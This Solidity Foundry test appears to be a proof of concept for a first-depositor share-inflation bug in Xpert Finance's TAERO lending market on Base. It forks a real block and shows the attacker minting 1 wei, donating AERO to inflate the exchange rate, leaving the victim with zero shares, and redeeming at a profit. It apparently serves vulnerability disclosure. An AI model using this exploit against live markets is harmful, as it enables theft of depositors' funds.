// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.25;

import { Test, console2 } from "forge-std/Test.sol";

interface ITErc20 {
    function mint(uint256 mintAmount) external returns (uint256);
    function redeem(uint256 redeemTokens) external returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function exchangeRateStored() external view returns (uint256);
}

interface IERC20 {
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

/// Xpert Finance (Base) — HIGH-2: First Depositor Share Inflation.
/// Forked at block 45975796, the real historical block where TAERO (the AERO market) was
/// already deployed and listed in the Comptroller (markets(TAERO).isListed == true) but had
/// never received a single mint (totalSupply == 0) — confirmed on-chain, not assumed. This
/// is the real "first depositor" moment every Compound V2 fork has at market listing. The
/// attacker and victim's token balances are funded with `deal` (standard Foundry practice for
/// supplying test accounts with a real ERC20 they'd hold in the wild) — the vulnerable
/// contract itself (TAERO, real deployed bytecode) is never mocked or altered.
contract POC_FirstDepositorInflation is Test {
    address constant TAERO = 0x5e935D83268adB44992e25Bcf39E8d3f03cf906f;
    address constant AERO  = 0x940181a94A35A4569E4529A3CDfB74e38FD98631;

    uint256 constant PIN_BLOCK = 45975796;

    address attacker;
    address victim;

    function setUp() public {
        vm.createSelectFork(vm.envString("BASE_RPC_URL"), PIN_BLOCK);
        attacker = makeAddr("attacker");
        victim = makeAddr("victim");

        assertEq(ITErc20(TAERO).totalSupply(), 0, "market already has deposits");
    }

    function test_firstDepositorInflation() public {
        uint256 donationAmount = 5e18; // 5 AERO
        deal(AERO, attacker, 1 + donationAmount);

        vm.startPrank(attacker);
        IERC20(AERO).approve(TAERO, 1);
        uint256 err = ITErc20(TAERO).mint(1);
        require(err == 0, "attacker mint failed");
        console2.log("attacker tAERO after 1-wei mint", ITErc20(TAERO).balanceOf(attacker));

        IERC20(AERO).transfer(TAERO, donationAmount); // bypasses mint(), inflates exchangeRate
        vm.stopPrank();

        console2.log("exchangeRate after donation", ITErc20(TAERO).exchangeRateStored());

        uint256 victimDeposit = 1e15; // 0.001 AERO
        deal(AERO, victim, victimDeposit);

        vm.startPrank(victim);
        IERC20(AERO).approve(TAERO, victimDeposit);
        uint256 victimErr = ITErc20(TAERO).mint(victimDeposit);
        vm.stopPrank();

        uint256 victimShares = ITErc20(TAERO).balanceOf(victim);
        console2.log("victim mint() returned", victimErr);
        console2.log("victim tAERO shares received", victimShares);
        assertEq(victimShares, 0, "victim should receive 0 shares to integer truncation");

        vm.startPrank(attacker);
        uint256 attackerShares = ITErc20(TAERO).balanceOf(attacker);
        uint256 redeemErr = ITErc20(TAERO).redeem(attackerShares);
        require(redeemErr == 0, "redeem failed");
        vm.stopPrank();

        uint256 attackerFinalAero = IERC20(AERO).balanceOf(attacker);
        console2.log("attacker final AERO balance", attackerFinalAero);
        console2.log("victim's absorbed deposit (wei)", victimDeposit);

        // Attacker funded donation + 1 wei; recovering materially more than that confirms
        // the victim's deposit was absorbed into the attacker's redemption.
        assertGt(attackerFinalAero, donationAmount, "attacker did not profit from victim deposit");
    }
}
